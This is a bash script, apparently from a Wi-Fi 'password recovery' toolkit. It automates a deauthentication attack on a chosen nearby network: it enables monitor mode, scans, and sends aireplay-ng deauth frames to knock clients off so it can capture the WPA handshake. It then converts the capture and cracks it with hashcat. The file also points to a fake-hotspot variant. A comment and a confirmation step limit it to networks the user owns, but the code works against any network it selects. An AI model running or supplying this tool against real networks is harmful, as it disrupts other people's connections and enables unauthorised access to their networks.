#!/usr/bin/env bash
#
# air-recover.sh — local Wi-Fi password recovery, DEAUTH method.
#
# FOR RECOVERING THE PASSWORD OF A NETWORK YOU OWN / ARE AUTHORISED TO TEST.
# See README.md. The fake-hotspot alternative is ./hotspot.sh.
#
# Flow: monitor mode -> scan top 10 -> pick -> deauth-assisted handshake capture
#       -> [yes] convert to .hc22000 -> [yes] crack (choose an attack strategy)
#
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
# shellcheck source=lib.sh
source "$HERE/lib.sh"

IFACE="${1:-$IFACE}"
DEAUTH_COUNT="${DEAUTH_COUNT:-5}"        # deauth packets per round (0 = passive only)

trap cleanup EXIT
trap 'exit 130' INT TERM

need sudo airmon-ng airodump-ng aireplay-ng hcxpcapngtool hashcat
[[ -e "/sys/class/net/$IFACE" ]] || die "interface not found: $IFACE"

confirm_authorised

log "Enabling monitor mode on $IFACE..."
sudo airmon-ng check kill >/dev/null 2>&1 || true
MON_IFACE="$(start_monitor "$IFACE")"
log "Monitor interface: $MON_IFACE"

scan_and_select

log "Capturing handshake. A short deauth each round nudges a connected device to"
log "reconnect, which puts the WPA 4-way handshake on the air to be captured."
sudo airodump-ng --bssid "$BSSID" --channel "$CHANNEL" \
    --write "$CAP" --output-format pcap "$MON_IFACE" >/dev/null 2>&1 &
PIDS+=("$!")
sleep 3

GOT=0
for ((r=1; r<=CAP_ROUNDS; r++)); do
    log "Round $r/$CAP_ROUNDS..."
    [[ "$DEAUTH_COUNT" -gt 0 ]] && \
        sudo aireplay-ng --deauth "$DEAUTH_COUNT" -a "$BSSID" "$MON_IFACE" >/dev/null 2>&1 || true
    sleep "$ROUND_SECS"
    latest="$(ls -t "$CAP"-*.cap 2>/dev/null | head -1 || true)"
    if [[ -n "$latest" ]] && have_handshake "$latest"; then GOT=1; PCAP="$latest"; break; fi
done
[[ "$GOT" -eq 1 ]] || die "no handshake captured — make sure a device is connected to '$ESSID', then retry"
log "Handshake captured: $PCAP"

convert_gate || exit 0
crack_gate
log "Done. Files in: $SESSION"
